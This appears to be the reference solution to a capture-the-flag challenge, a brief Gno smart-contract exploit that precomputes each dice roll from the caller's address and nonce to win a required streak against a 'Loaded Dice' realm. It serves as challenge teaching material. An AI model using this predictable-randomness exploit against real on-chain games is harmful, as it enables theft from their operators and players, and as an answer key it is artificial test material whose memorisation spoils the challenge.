// Package heist06 is the reference exploit for Cask 6, Loaded Dice.
// SPOILER: read the dice before you throw them.
package heist06

import dice "gno.land/r/nym-tavernheist001/cellar/dice/v0"

// Run calls Streak rolls, each one computed before it is thrown.
func Run(cur realm) {
	me := cur.Previous().Address()
	for i := 0; i < dice.Streak; i++ {
		dice.Roll(cross(cur), dice.Face(me, dice.Nonce(me)))
	}
}
